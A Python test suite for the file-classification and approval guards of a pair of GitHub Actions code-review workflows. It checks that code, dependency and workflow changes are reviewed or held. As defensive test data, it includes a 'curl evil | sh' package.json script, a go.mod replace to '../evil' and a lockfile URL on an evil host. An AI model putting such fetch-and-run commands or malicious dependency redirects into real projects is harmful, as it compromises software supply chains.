# SPDX-License-Identifier: AGPL-3.0-only
"""code-review.yml v5.21.0 and code-review-claude.yml v1.3.6: the review guards
(code only).

Behavioural: the not-code split, the designed exit, the daily Codex budget,
the model pin, code-review-claude.yml's wait step and its route check are read
out of the workflows and run under bash and jq against stubs; the rest is
checked as text, at the line that decides it.

  S  NOT_CODE_SH's cr_split over a pulls/N/files list: CI configuration,
     build and image files, CI scripts, manifests and lockfiles, CI test
     data and documents are not code; a .go, .py or .sh source file is code;
     a file renamed from code to not-code stays code (both names count); an
     entry that is not a file object is code (fail closed). cr_not_code_re
     adds a repository's review_not_code_paths only on GitHub.
  R2 the second review: A a mixed head's held or sensitive not-code files
     need the second approver (CR_HELD, cr_sensitive); B generated files only on a
     generated_verified check green at the head; C data under a source tree
     is code; D go.sum hashes, foreign pseudo-versions, package.json tags.
  A  a head with no code file: approved only once CI Gate is green (the
     check comes before nocode=true, and a pending gate is a designed exit),
     with the no-code body; one the workflow-change guard holds waits for an
     allowlisted approval (skip=infosec-hold) and no model.
  M  a mixed head: the review reads the code files only (the pathspec
     exclusions and the code-only tier).
  G1 one round per head: a verdict of the reviewer at the sha, standing or
     dismissed, ends the round (skip=reviewed); a green head settles
     REVIEW_STABLE_SECONDS first.
  G2 the daily budget: unset, not a number, reached or unread routes the
     round to Claude with a notice and exit 0; under it, Codex is called; a
     usage-limit refusal recorded today routes it to Claude too (G5).
  G4 the model pin: gpt-6.2-sol is the default; a model off CODEX_MODELS is
     never run; CODEX_DEEP_MODEL only on the deep tier.
  G6 designed_exit: red by default, success with a notice under
     REVIEW_GATE=status; Y-6 names statuses and write-all.
  G7 the daily summary line's fields.
  L  a head that changes code is reviewed with no label and on any branch
     (GitHub); a push is a round event; no "not a SPEC row PR" refusal.
  C  code-review-claude.yml: when the route chooses Claude the round needs no
     marker and none of the marker's backing checks; the fallback after a
     Codex failure keeps them; B5 counts OPEN PRs from the head branch; a
     round with no unavailable marker stops unless the recomputed route is
     Claude's.
  W  wiring: versions, changelog, README, Docs Gate.

Run: python3 -I software/templates/github-actions/testdata/code-review-v5210-tests.py [workflow]
"""
import base64
import json
import os
import pathlib
import re
import subprocess
import sys
import tempfile
import textwrap
import time
import urllib.parse

HERE = pathlib.Path(__file__).resolve().parent
WORKFLOW = pathlib.Path(sys.argv[1]) if len(sys.argv) > 1 else HERE.parent / "code-review.yml"
WF = WORKFLOW.read_text()
CLL = (WORKFLOW.parent / "code-review-claude.yml").read_text()
_CL = WORKFLOW.parent / "CHANGELOG-code-review.md"
CHANGELOG = _CL.read_text() if _CL.is_file() else ""
failed = 0


def check(name, ok, detail=""):
    global failed
    print(f"{'ok  ' if ok else 'FAIL'} {name}{': ' + str(detail)[-400:] if detail and not ok else ''}")
    if not ok:
        failed += 1


def env_block(name):
    """A `NAME: |` block of the workflow env, dedented."""
    m = re.search(rf"\n  {name}: \|\n((?:    [^\n]*\n|\n)+?)(?=  \S|\S)", WF)
    return "".join(l[4:] + "\n" for l in m.group(1).split("\n")) if m else ""


def env_scalar(name):
    m = re.search(rf"\n  {name}: '([^\n]*)'\n", WF) or re.search(rf"\n  {name}: ([^\n']*)\n", WF)
    return m.group(1).replace("''", "'") if m else ""


def bash(script, env=None, cwd=None):
    e = {"PATH": os.environ["PATH"], "HOME": cwd or "/nonexistent"}
    e.update(env or {})
    r = subprocess.run(["bash", "-c", script], env=e, capture_output=True, text=True, timeout=120, cwd=cwd)
    return r.returncode, r.stdout + r.stderr


NOT_CODE_SH = env_block("NOT_CODE_SH")
NON_CODE_PATHS = env_scalar("NON_CODE_PATHS")
REVIEWED_PATHS = env_scalar("REVIEWED_PATHS")
check("S NOT_CODE_SH and NON_CODE_PATHS are in the workflow env",
      "cr_split()" in NOT_CODE_SH and "cr_not_code_re()" in NOT_CODE_SH and "cr_facts()" in NOT_CODE_SH
      and NON_CODE_PATHS.startswith("^("))
check("S NON_CODE_PATHS is defined once, in the env", WF.count("\n  NON_CODE_PATHS: ") == 1)
check("S no generated-header rule: a file is generated only by its exact pattern", "DO NOT EDIT" not in NOT_CODE_SH)

BASE, HEAD = "b" * 40, "c" * 40
# The stub forge: curl serves $D/srv/<path after /repos/o/r>, its HTTP code from a .code file beside it (200).
CURL = r'''
curl() {
  local o='' u='' a
  while [ $# -gt 0 ]; do
    case "$1" in -o) o=$2; shift 2 ;; -w|-H|--max-time|--retry|--proto) shift 2 ;; -*) shift ;; *) u=$1; shift ;; esac
  done
  a=${u#https://api.test/repos/o/r/}; a=${a//\//_}; a=${a//\?/_}; a=${a//=/_}
  echo "$u" >> "$D/urls"
  if [ -f "$D/srv/$a.code" ]; then printf '%s' "$(cat "$D/srv/$a.code")"; [ ! -f "$D/srv/$a" ] || cp "$D/srv/$a" "$o"; return 0; fi
  if [ -f "$D/srv/$a" ]; then cp "$D/srv/$a" "$o"; printf 200; else printf 404; fi
}
'''


def srvname(path):
    return path.replace("/", "_").replace("?", "_").replace("=", "_")


def b64(text):
    """The forge's contents and blobs answers wrap base64 at 60 characters; jq's @base64d refuses a newline."""
    raw = base64.b64encode(text.encode()).decode()
    return "".join(raw[i:i + 60] + "\n" for i in range(0, len(raw), 60))


def split(files, base=None, head=None, ext=None, ext_code=None, trees=True, truncated=False, blobs=None, facts=True,
          gen=None, checks=None, held=False):
    """cr_split over FILES with cr_not_code_re and cr_facts against the stub forge. base/head: {path: (mode, content)}
    for the two trees (default: every changed name, a regular file at both)."""
    names = [n for f in files if isinstance(f, dict) for n in (f.get("filename"), f.get("previous_filename")) if isinstance(n, str)]
    base = {n: ("100644", "") for n in names} if base is None else base
    head = {n: ("100644", "") for n in names} if head is None else head
    with tempfile.TemporaryDirectory() as d:
        srv = os.path.join(d, "srv")
        os.mkdir(srv)
        sha = lambda s, p: format(abs(hash((s, p))) % (16 ** 40), "040x")
        for side, commit, t in (("base", BASE, base), ("head", HEAD, head)):
            tree = [{"path": p, "mode": m, "type": "blob", "sha": sha(side, p)} for p, (m, _) in t.items()]
            if trees:
                json.dump({"tree": tree, "truncated": truncated}, open(os.path.join(srv, srvname(f"git/trees/{commit}?recursive=1")), "w"))
            for p, (m, c) in t.items():
                json.dump({"content": b64(c), "encoding": "base64"},
                          open(os.path.join(srv, srvname(f"git/blobs/{sha(side, p)}")), "w"))
        if ext is not None or gen is not None:
            data = {k: v for k, v in (("review_not_code_paths", ext), ("generated_verified", gen)) if v is not None}
            json.dump({"content": b64(json.dumps(data))},
                      open(os.path.join(srv, srvname(f"contents/.github/ci-template-data.json?ref={BASE}")), "w"))
        for name, runs in (checks or {}).items():
            json.dump({"check_runs": runs}, open(os.path.join(srv, srvname(
                f"commits/{HEAD}/check-runs?check_name={urllib.parse.quote(name, safe='')}&filter=latest&per_page=100")), "w"))
        if ext_code is not None:
            open(os.path.join(srv, srvname(f"contents/.github/ci-template-data.json?ref={BASE}") + ".code"), "w").write(ext_code)
        p = os.path.join(d, "f.json")
        json.dump(files, open(p, "w"))
        call = ('cr_split "$F" "$(cr_not_code_re "$B")" "$(cr_facts "$F" "$B" "$H")" "$(cr_gen_re "$B" "$H")"' if facts
                else 'cr_split "$F" "$(cr_not_code_re "$B")"')
        if held:
            call = 'cr_held "$(cat "$F")" "$B" "$H" && printf \'{"held": %s}\\n\' "$CR_HELD"'
        rc, out = bash(CURL + NOT_CODE_SH + call,
                       {"F": p, "D": d, "B": BASE, "H": HEAD, "FORGE": "github", "NON_CODE_PATHS": NON_CODE_PATHS,
                        "REPO_API": "https://api.test/repos/o/r"}, d)
    try:
        return json.loads([x for x in out.strip().splitlines() if x.startswith("{")][-1]) if rc == 0 else None
    except (ValueError, IndexError):
        return None


def one(f, **kw):
    s = split([{"filename": f, "status": "modified"}], **kw)
    return None if s is None else ("code" if [c["filename"] for c in s["code"]] == [f] and not s["not"] and not s["hold"]
                                   else "not" if s == {"code": [], "not": [f], "hold": []}
                                   else "hold" if s == {"code": [], "not": [], "hold": [f]} else s)


# v5.26.4 (#487): one argument or environment string holds at most 128 KB on Linux; 3000 files (the list's maximum) with
# long paths are split all the same. Of the dependency manifests the first 20 are read, the rest is held.
LONG = "/".join(["a-long-directory-name-%d" % i for i in range(7)])
many = ([{"filename": f"{LONG}/m{i:04d}/go.mod", "status": "modified"} for i in range(1000)]
        + [{"filename": f"{LONG}/c{i:04d}/main.go", "status": "modified"} for i in range(1000)]
        + [{"filename": f"{LONG}/d{i:04d}/Makefile", "status": "modified"} for i in range(1000)])
MODT = "module m\ngo 1.22\nrequire x.io/y v1.0.0\n"
names3 = [f["filename"] for f in many]
mods = names3[:1000]
check("F the long list: its deps alone are over 128 KB", len(json.dumps({m: "hold" for m in mods})) > 131072)
TB = {n: ("100644", MODT if n in mods[:20] else "") for n in names3}
TH = {n: ("100644", MODT.replace("v1.0.0", "v1.0.1") if n in mods[:20] else "") for n in names3}
s = split(many, base=TB, head=TH)
check("F 3000 files with long paths are split: 20 version bumps and the Makefiles not code, the other manifests held",
      s is not None and sorted(c["filename"] for c in s["code"]) == sorted(names3[20:2000]) and s["hold"] == mods[20:]
      and sorted(s["not"]) == sorted(mods[:20] + names3[2000:]), s and {k: len(v) for k, v in s.items()})
s = split(many[:1000] + many[2000:], base=TB, head=TH)
check("F the same without a source file: no code, the manifests held",
      s is not None and s["code"] == [] and s["hold"] == mods[20:] and len(s["not"]) == 1020, s and {k: len(v) for k, v in s.items()})
s = split(many[:1000], base=TB, head=TH, held=True)
check("F cr_held over 980 held files with long paths: the first 20, a list a later program can take",
      s is not None and s["held"] == mods[20:40], str(s)[-300:])

NOT_CODE = [".github/workflows/ci.yml", ".gitea/workflows/ci.yml", "Makefile", "GNUmakefile", "build/rules.mk",
            "Dockerfile", "docker/Dockerfile.builder", "Containerfile", "LICENSE", "LICENSE.apache", "NOTICE", "AUTHORS",
            "CODEOWNERS", "CHANGELOG.md", "scripts/ci-lint.sh", ".github/scripts/x.sh", ".devcontainer/devcontainer.json",
            "README.md", "docs/guide/install.txt", "testdata/golden.bin",
            "software/templates/github-actions/testdata/code-review-v5200-tests.py", ".github/workflows/testdata/hold-tests.py"]
# The reviewer's attack paths and the suffix rule: a source suffix is code wherever it lives and whatever it is called.
CODE = ["cmd/main.go", "pkg/auth/x.go", "tools/gen.py", "scripts/release.sh", "src/lib.rs", "web/src/app.ts",
        "pkg/auth/Dockerfile_backdoor.go", "internal/x/Containerfile.go", "pkg/auth/LICENSE_check.go", "pkg/a/NOTICE.go",
        "pkg/a/LICENSE.go", "build/evil.go", "internal/dist/dist.go", "docs/x.go", "testdata/x.go",
        "software/templates/github-actions/testdata/fake.go", "scripts/code-review-v5210-tests.py",
        "testdata/code-review-v9999-tests.py", "pkg/x.pb.h", "pkg/x_pb2.py", "build/pack.sh", "ci/run.sh", "x.S", "boot.s",
        "link.ld", "android/build.gradle.kts", "dist/server.go", "Dockerfile.go", "web/x.svelte", "db/1.sql", "api/x.proto",
        "Makefile.d/x", "LICENSES/x", "api/v1/x.pb.go", "api/v1/x_grpc.pb.go", "dist/app.js", "web/dist/assets/app.mjs",
        "web/app.js.map"]
for f in NOT_CODE:
    v = one(f)
    check(f"S {f} is not code", v == "not", v)
for f in CODE:
    v = one(f)
    check(f"S {f} is code", v == "code", v)
s = split([{"filename": "docs/old-main.md", "previous_filename": "cmd/main.go", "status": "renamed"}])
check("S a file renamed from code to not-code still counts as code (both names)",
      s is not None and s["code"] == [{"filename": "docs/old-main.md", "previous_filename": "cmd/main.go"}] and s["not"] == [], s)
s = split([{"filename": "docs/b.md", "previous_filename": "docs/a.md", "status": "renamed"}])
check("S a rename inside not-code is not code, both names listed", s == {"code": [], "not": ["docs/a.md", "docs/b.md"], "hold": []}, s)
s = split([{"filename": "cmd/main.go", "status": "modified"}, {"filename": "README.md", "status": "modified"},
           {"filename": ".github/workflows/ci.yml", "status": "modified"}])
check("S a mixed head splits into its code and its not-code files",
      s is not None and [c["filename"] for c in s["code"]] == ["cmd/main.go"] and s["not"] == [".github/workflows/ci.yml", "README.md"], s)
s = split([{"filename": 7}, "x"])
check("S an entry that is not a file object is code (fail closed)", s is not None and len(s["code"]) == 2, s)
check("S a list that is not an array fails", split({"filename": "a"}) is None)

# Submodule pointers and symlinks are code wherever they are.
check("S a submodule pointer (mode 160000 at the head) is code", one("docs/vendor-docs", head={"docs/vendor-docs": ("160000", "")}) == "code")
s = split([{"filename": "docs/mod", "status": "modified", "patch": "@@ -1 +1 @@\n-Subproject commit aaa\n+Subproject commit bbb"}])
check("S a 'Subproject commit' patch is code", s is not None and len(s["code"]) == 1, s)
check("S a symlink at the head is code", one("docs/link.md", head={"docs/link.md": ("120000", "../cmd/main.go")}) == "code")
check("S a symlink at the base (replaced by a file) is code",
      one("docs/link.md", base={"docs/link.md": ("120000", "x")}) == "code")
check("S a path in neither tree is code", one("docs/x.md", base={}, head={}) == "code")
check("S an unread tree: every file is code", one("README.md", trees=False) == "code")
check("S a truncated tree: every file is code", one("README.md", truncated=True) == "code")
check("S no facts at all (the third argument missing): every file is code", one("README.md", facts=False) == "code")

# The per-repository extension: base commit only, adds only, fails closed.
check("S the extension adds a not-code path", one("assets/logo.svg", ext=["^assets/.+\\.svg$"]) == "not")
check("S without it that path is code", one("assets/logo.svg") == "code")
check("S the extension never makes a source suffix not code", one("assets/x.go", ext=["^assets/.+$"]) == "code")
for bad, why in ((["^.*$"], "matches everything"), ([".*"], "not anchored"), (["^assets/.+\\.svg"], "no $"),
                 (["^(a$"], "not a regex"), (["^.+\\.txt$"], "matches a generic path"), (["^x$"], "matches x"),
                 ("^a$", "not a list"), ([3], "not a string")):
    check(f"S a bad extension ({why}) fails closed: README.md is code", one("README.md", ext=bad) == "code")
check("S an unread ci-template-data.json (HTTP 500) fails closed", one("README.md", ext_code="500") == "code")
check("S no ci-template-data.json (404): NON_CODE_PATHS alone", one("README.md") == "not")
rc, out = bash(NOT_CODE_SH + 'cr_not_code_re "$B"', {"NON_CODE_PATHS": NON_CODE_PATHS, "B": "a" * 40})
check("S off GitHub cr_not_code_re is NON_CODE_PATHS alone", rc == 0 and out.strip() == NON_CODE_PATHS, out)
rc, out = bash(NOT_CODE_SH + 'cr_facts /dev/null "$B" "$B"', {"B": "a" * 40})
check("S off GitHub cr_facts is null (every file code)", rc == 0 and out.strip() == "null", out)
check("S the extension is read at the BASE commit",
      ".review_not_code_paths // []" in NOT_CODE_SH and "/contents/.github/ci-template-data.json?ref=$b" in NOT_CODE_SH)
check("S ci-template-data.json is on REVIEWED_PATHS (held for the Tenant App)",
      re.search(REVIEWED_PATHS, ".github/ci-template-data.json") is not None)

# Dependencies: a version change of what the base requires is not code; anything more is held.
GOMOD = "module example.com/m\n\ngo 1.22\n\nrequire (\n\tgithub.com/a/b v1.2.0\n\tgolang.org/x/c v0.1.0 // indirect\n)\n"


def dep(path, old, new):
    return one(path, base={path: ("100644", old)}, head={path: ("100644", new)})


check("S go.mod: a require version bump is not code", dep("go.mod", GOMOD, GOMOD.replace("v1.2.0", "v1.3.0")) == "not")
check("S go.mod: a single-line require bump is not code",
      dep("go.mod", "module m\ngo 1.22\nrequire x.io/y v1.0.0\n", "module m\ngo 1.22\nrequire x.io/y v1.0.1\n") == "not")
for name, new in (("a replace", GOMOD + "replace github.com/a/b => ../evil\n"),
                  ("an exclude", GOMOD + "exclude github.com/a/b v1.1.0\n"),
                  ("a new module path", GOMOD.replace(")\n", "\tgithub.com/evil/x v1.0.0\n)\n")),
                  ("a removed module path", GOMOD.replace("\tgolang.org/x/c v0.1.0 // indirect\n", "")),
                  ("a go line change", GOMOD.replace("go 1.22", "go 1.23")),
                  ("a toolchain line", GOMOD + "toolchain go1.23.1\n"),
                  ("a replace block", GOMOD + "replace (\n\tgithub.com/a/b v1.2.0 => github.com/evil/b v1.2.0\n)\n"),
                  ("an exclude block", GOMOD + "exclude (\n\tgithub.com/a/b v1.1.0\n)\n"),
                  ("a module line change", GOMOD.replace("example.com/m", "example.com/n")),
                  ("an unclosed block", GOMOD.replace(")\n", ""))):
    check(f"S go.mod: {name} is held", dep("go.mod", GOMOD, new) == "hold")
SUM = "github.com/a/b v1.2.0 h1:aaa=\ngithub.com/a/b v1.2.0/go.mod h1:bbb=\n"
check("S go.sum: a new version of a module already in it is not code",
      dep("go.sum", SUM, SUM.replace("v1.2.0", "v1.3.0")) == "not")
check("S go.sum: a module path not in the base's is held", dep("go.sum", SUM, SUM + "github.com/evil/x v1.0.0 h1:ccc=\n") == "hold")
check("S go.sum: a malformed line is held", dep("go.sum", SUM, SUM + "garbage\n") == "hold")
PKG = json.dumps({"name": "w", "scripts": {"build": "vite build"}, "dependencies": {"react": "^18.2.0"},
                  "devDependencies": {"vite": "5.0.0"}}, indent=2)
check("S package.json: a version bump is not code", dep("package.json", PKG, PKG.replace("^18.2.0", "^18.3.1")) == "not")
for name, new in (("a new dependency name", PKG.replace('"react": "^18.2.0"', '"react": "^18.2.0", "evil": "1.0.0"')),
                  ("a version that is a URL", PKG.replace("^18.2.0", "github:evil/react#main")),
                  ("a file: version", PKG.replace("^18.2.0", "file:../evil")),
                  ("a scripts change", PKG.replace("vite build", "curl evil | sh")),
                  ("a removed dependency", PKG.replace('"react": "^18.2.0"', ''))):
    check(f"S package.json: {name} is held", dep("package.json", PKG, new) == "hold")
LOCK = {"name": "w", "lockfileVersion": 3, "packages": {
    "": {"name": "w", "dependencies": {"react": "^18.2.0"}},
    "node_modules/react": {"version": "18.2.0", "resolved": "https://registry.npmjs.org/react/-/react-18.2.0.tgz", "integrity": "sha512-a"}}}
bump = json.loads(json.dumps(LOCK))
bump["packages"][""]["dependencies"]["react"] = "^18.3.1"
bump["packages"]["node_modules/react"].update(version="18.3.1", resolved="https://registry.npmjs.org/react/-/react-18.3.1.tgz", integrity="sha512-b")
check("S package-lock.json: even a version bump of an existing package is held (no version-only rule for a lockfile)",
      dep("package-lock.json", json.dumps(LOCK), json.dumps(bump)) == "hold")
evil = json.loads(json.dumps(bump))
evil["packages"]["node_modules/react"]["resolved"] = "https://evil.test/react.tgz"
check("S package-lock.json: a resolved URL off the npm registry is held", dep("package-lock.json", json.dumps(LOCK), json.dumps(evil)) == "hold")
new = json.loads(json.dumps(bump))
new["packages"]["node_modules/evil"] = {"version": "1.0.0"}
check("S package-lock.json: a new package is held", dep("package-lock.json", json.dumps(LOCK), json.dumps(new)) == "hold")
for f in ("yarn.lock", "web/pnpm-lock.yaml", "Cargo.lock", "requirements.txt", "go.work", "gradle/wrapper/gradle-wrapper.jar",
          "vendor/modules.txt", "Gemfile.lock"):
    check(f"S {f} is held (no version-only rule for it)", one(f) == "hold", one(f))
s = split([{"filename": "go.mod", "status": "renamed", "previous_filename": "old/go.mod"}])
check("S a renamed go.mod is held", s is not None and s["code"] == [] and s["hold"] == ["go.mod", "old/go.mod"], s)
s = split([{"filename": "go.mod", "status": "added"}], base={})
check("S an added go.mod is held", s is not None and s["hold"] == ["go.mod"], s)
s = split([{"filename": "cmd/main.go", "status": "modified"}, {"filename": "yarn.lock", "status": "modified"}])
check("S in a head with code, a held file is reviewed as code and listed in hold (the Tenant App approves the head too)",
      s is not None and [c["filename"] for c in s["code"]] == ["cmd/main.go", "yarn.lock"] and s["hold"] == ["yarn.lock"], s)
check("S a held head (hold or ci-template-data.json) is held= for the guard, which InfoSec's guard cannot release",
      WF.count('jq -e \'(.hold | length) > 0 or (.not | index(".github/ci-template-data.json")) != null\' <<<"$split" >/dev/null && held=true') == 2
      and 'if [ "${HELD:-}" = true ] || { [ "${SENSITIVE:-}" = true ] && [ "${INFOSEC:-}" != true ]; }; then' in WF)
check("S the required gate does not exempt a held head", WF.count('[ "$(jq \'.hold | length\' <<<"$split")" = 0 ] || rr=0') == 2)
check("S every cr_split call passes cr_facts of the base and the head",
      WF.count('split=$(cr_split ') == 5 and WF.count('"$(cr_facts ') == 6
      and WF.count('"$(cr_facts cr-held.json "$b" "$h" "$@")"') == 1 and WF.count('cr_facts "$WORK/tier-all.json" "${BASE_SHA:-}" "${EVENT_SHA:-}"') == 1
      and 'cr_facts "$W/files.json" "$base_sha" "$EVENT_SHA"' in CLL)

# R2 (the second review of v5.21.0): A, B, C and D, with the reviewer's failing inputs.
GHA_APP = {"slug": "github-actions"}
HAJ = env_block("HEAD_APPROVAL_JQ")
AENV = {k: env_scalar(k) for k in ("TENANT_APPROVER_ID", "SENSITIVE_PATHS", "SENSITIVE_WORDS", "SENSITIVE_PARTS",
                                   "REVIEWED_PATHS", "CONFIG_ONLY_EXCLUDE")}
AENV.update(SENSITIVE_REPO_PATHS="", CR_HELD="[]")
CODEX = {"user": {"login": "codex", "id": 5, "type": "User"}, "state": "APPROVED", "commit_id": HEAD, "id": 1, "submitted_at": "2026-01-01T00:00:00Z"}
TENANT = {"user": {"login": "automatethethings-agent[bot]", "id": int(AENV["TENANT_APPROVER_ID"] or 0), "type": "Bot"},
          "state": "APPROVED", "commit_id": HEAD, "id": 2, "submitted_at": "2026-01-01T00:01:00Z"}


def approval(files, reviews, **env):
    e = dict(AENV, **env)
    e = {k: v for k, v in e.items() if v is not None}
    with tempfile.TemporaryDirectory() as d:
        json.dump(reviews, open(d + "/r", "w")); json.dump(files, open(d + "/f", "w"))
        rc, out = bash('jq -sc --arg s "$H" "$HAJ"\'{reviews: .[0], files: .[1]} | cr_head_approval("codex"; "codex"; $s; "dev")\' "$D/r" "$D/f"',
                       dict(e, HAJ=HAJ, H=HEAD, D=d), d)
    try:
        return json.loads(out.strip().splitlines()[-1]) if rc == 0 else None
    except (ValueError, IndexError):
        return None


A_IN = [{"filename": "pkg/x/a.go", "status": "modified"}, {"filename": ".github/workflows/ci.yml", "status": "modified",
        "patch": "@@ -1 +1,2 @@\n on:\n+  pull_request_target:"}]
s = split(A_IN)
check("R2 A the reviewer's mixed head: the model reviews pkg/x/a.go, the workflow is not code (its exclusion list)",
      s is not None and [c["filename"] for c in s["code"]] == ["pkg/x/a.go"] and s["not"] == [".github/workflows/ci.yml"], s)
NOTICE = re.search(r"\n(            hn=\$\(jq .*?\n            \[ \"\$code\" = false \] .*?\n)", WF)
check("R2 A the guard names the held files of a mixed head, in both copies", NOTICE is not None and WF.count(NOTICE.group(1)) == 2)
if NOTICE and s:
    rc, out = bash(textwrap.dedent(NOTICE.group(1)), dict(AENV, split=json.dumps(s), code="true"))
    check("R2 A the mixed head's notice: HELD for the Tenant App, naming .github/workflows/ci.yml",
          rc == 0 and "::notice::HELD for the Tenant App: .github/workflows/ci.yml." in out, out)
    rc, out = bash(textwrap.dedent(NOTICE.group(1)), dict(AENV, split=json.dumps({"code": [{"filename": "pkg/x/a.go"}], "not": ["README.md"], "hold": []}), code="true"))
    check("R2 A a mixed head with only plain not-code files has no notice", rc == 0 and "HELD" not in out, out)
paths = ["pkg/x/a.go", ".github/workflows/ci.yml"]
a = approval(paths, [CODEX])
check("R2 A the reviewer's mixed head with the model's approval alone ends HELD (state NONE), naming the workflow",
      a is not None and a["state"] == "NONE" and a["sensitive"] and ".github/workflows/ci.yml" in a.get("why", ""), a)
a = approval(paths, [CODEX, TENANT])
check("R2 A ... and queues with both the model's and the Tenant App's approval of the head", a is not None and a["state"] == "APPROVED", a)
for f in (".github/scripts/release.sh", ".github/actions/setup/action.yml", ".github/CODEOWNERS", ".github/ci-template-data.json",
          ".goreleaser.yaml", "deploy/release-config.json", "CODEOWNERS"):
    a = approval(["pkg/x/a.go", f], [CODEX])
    want = f != "CODEOWNERS"
    check(f"R2 A pkg/x/a.go + {f}: {'held for the Tenant App' if want else 'not held (a root CODEOWNERS is on neither list)'}",
          a is not None and (a["state"] == "NONE") == want, a)
a = approval(["pkg/x/a.go", "go.mod"], [CODEX], CR_HELD='["go.mod"]')
check("R2 A a held dependency change in a mixed head (CR_HELD) needs the Tenant App too", a is not None and a["state"] == "NONE" and "go.mod" in a["why"], a)
for k in ("CR_HELD", "REVIEWED_PATHS", "CONFIG_ONLY_EXCLUDE"):
    check(f"R2 A the head approval fails closed with {k} unset", approval(paths, [CODEX, TENANT], **{k: None}) is None)
check("R2 A every approval site (both gates, the queue, norunner) computes CR_HELD before it reads the head approval",
      WF.count('eval "$NOT_CODE_SH"; cr_held "$paths" "$(jq -r \'.base.sha\' <<<"$pr")" ') == 4
      and all(WF.rfind("cr_held \"$paths\"", 0, i) > WF.rfind("cr_head_approval($u; $l; $s; $a)", 0, i) - 99999 for i in [m.start() for m in re.finditer(r"cr_head_approval\(\$u; \$l; \$s; \$a\)'", WF)]))
GOMOD_R = GOMOD + "replace github.com/a/b => ../evil\n"
h = split([{"filename": "pkg/x/a.go", "status": "modified"}, {"filename": "go.mod", "status": "modified"}],
          base={"pkg/x/a.go": ("100644", ""), "go.mod": ("100644", GOMOD)}, head={"pkg/x/a.go": ("100644", ""), "go.mod": ("100644", GOMOD_R)}, held=True)
check("R2 A cr_held: a go.mod replace in a mixed head is held", h == {"held": ["go.mod"]}, h)
h = split(A_IN, held=True)
check("R2 A cr_held: the reviewer's head holds no dependency (the workflow is sensitive by path)", h == {"held": []}, h)
h = split([{"filename": "pkg/x/a.go", "status": "modified"}, {"filename": "go.mod", "status": "modified"}], trees=False, held=True)
check("R2 A cr_held: with the trees unread, a dependency file is held", h == {"held": ["go.mod"]}, h)

# B: generated patterns are not code only with a named regeneration check green at the head.
GV = [{"pattern": "^api/.+\\.pb\\.go$", "check": "proto regen"}]
OK = {"proto regen": [{"id": 3, "name": "proto regen", "status": "completed", "conclusion": "success", "app": GHA_APP}]}
for f in ("pkg/auth/real.pb.go", "api/v1/x_grpc.pb.go", "dist/app.js", "web/dist/assets/app.mjs", "web/app.js.map", "dist/style.css"):
    check(f"R2 B {f} is code with no generated_verified entry", one(f) == "code", one(f))
check("R2 B api/v1/x.pb.go is not code with an entry whose check is green at the head", one("api/v1/x.pb.go", gen=GV, checks=OK) == "not")
check("R2 B the reviewer's pkg/auth/real.pb.go, outside the entry's pattern, is code", one("pkg/auth/real.pb.go", gen=GV, checks=OK) == "code")
for name, runs in (("red", [dict(OK["proto regen"][0], conclusion="failure")]),
                   ("running", [dict(OK["proto regen"][0], status="in_progress", conclusion=None)]),
                   ("absent", []),
                   ("green on an older run, red on the newest", [OK["proto regen"][0], dict(OK["proto regen"][0], id=4, conclusion="failure")]),
                   ("green from another App", [dict(OK["proto regen"][0], app={"slug": "evil"})])):
    v = one("api/v1/x.pb.go", gen=GV, checks={"proto regen": runs})
    check(f"R2 B the check {name} at the head: api/v1/x.pb.go is code", v == "code", v)
check("R2 B an entry never makes a non-generated file not code", one("api/v1/x.go", gen=[{"pattern": "^api/.+$", "check": "proto regen"}], checks=OK) == "code")
for bad, why in (([{"pattern": "api/.+\\.pb\\.go", "check": "proto regen"}], "unanchored"), ([{"pattern": "^(api$", "check": "x"}], "not a regex"),
                 ([{"pattern": "^api/.+\\.pb\\.go$", "check": "x&y=1"}], "a check name outside the charset"), ({"x": 1}, "not a list")):
    v = one("api/v1/x.pb.go", gen=bad, checks=OK)
    check(f"R2 B a malformed entry ({why}): the generated file is code", v == "code", v)
check("R2 B every cr_split call passes cr_gen_re of the base and the head", WF.count('"$(cr_gen_re "${BASE_SHA:-}" "${EVENT_SHA:-}" ') == 5)
check("R2 B the generated patterns are off NON_CODE_PATHS", not re.search(NON_CODE_PATHS, "api/x.pb.go") and not re.search(NON_CODE_PATHS, "dist/a.js")
      and not re.search(NON_CODE_PATHS, "web/a.js.map"))

# C: data files under a source tree are code.
for f in ("pkg/x/policy.json", "internal/cfg/default.yaml", "cmd/app/config.toml", "sdk/x/schema.yml", "api/openapi.yaml",
          "src/app.json", "web/config.json", "app/settings.ini", "pkg/x/testdata/vectors.json", "deploy/values.yaml", "config/x.json"):
    check(f"R2 C {f} is code", one(f) == "code", one(f))
for f in ("config.json", ".golangci.yml", "docs/api.yaml", ".github/dependabot.yml", "build/x.json", "ci/matrix.yaml", "testdata/golden.json"):
    check(f"R2 C {f} is not code (CI, build, docs or a root config)", one(f) == "not", one(f))
check("R2 C an extension cannot make a source-tree data file not code", one("pkg/x/policy.json", ext=["^pkg/.+\\.json$"]) == "code")
PKGW = json.dumps({"name": "w", "dependencies": {"react": "^18.2.0"}})
check("R2 C web/package.json keeps the dependency rule (a version bump is not code)",
      dep("web/package.json", PKGW, PKGW.replace("^18.2.0", "^18.3.1")) == "not")
check("R2 C sdk/rust/Cargo.toml is held, not code", one("sdk/rust/Cargo.toml") == "hold", one("sdk/rust/Cargo.toml"))

# D: the three dependency gaps.
SUMD = "github.com/a/b v1.2.0 h1:aaa=\ngithub.com/a/b v1.2.0/go.mod h1:bbb=\n"
check("R2 D go.sum: a module@version at the base whose hash changes is held", dep("go.sum", SUMD, SUMD.replace("h1:aaa=", "h1:evil=")) == "hold")
check("R2 D go.sum: its /go.mod hash changing is held", dep("go.sum", SUMD, SUMD.replace("h1:bbb=", "h1:evil=")) == "hold")
PS = "v1.2.1-0.20261201120000-0123456789ab"
check("R2 D go.sum: a new pseudo-version line of a module not ours is held",
      dep("go.sum", SUMD, SUMD + f"github.com/a/b {PS} h1:ccc=\n") == "hold")
SUMO = "github.com/jeremyhahn/go-x v1.0.0 h1:aaa=\n"
check("R2 D go.sum: a new pseudo-version line of one of ours is not code",
      dep("go.sum", SUMO, SUMO + f"github.com/jeremyhahn/go-x {PS} h1:ccc=\n") == "not")
for v in (PS, "v0.0.0-20261201120000-0123456789ab", "v1.3.0-pre.0.20261201120000-0123456789ab", "v2.0.1-0.20261201120000-0123456789ab+incompatible"):
    check(f"R2 D go.mod: an existing module becoming {v} (not ours) is held", dep("go.mod", GOMOD, GOMOD.replace("v1.2.0", v)) == "hold")
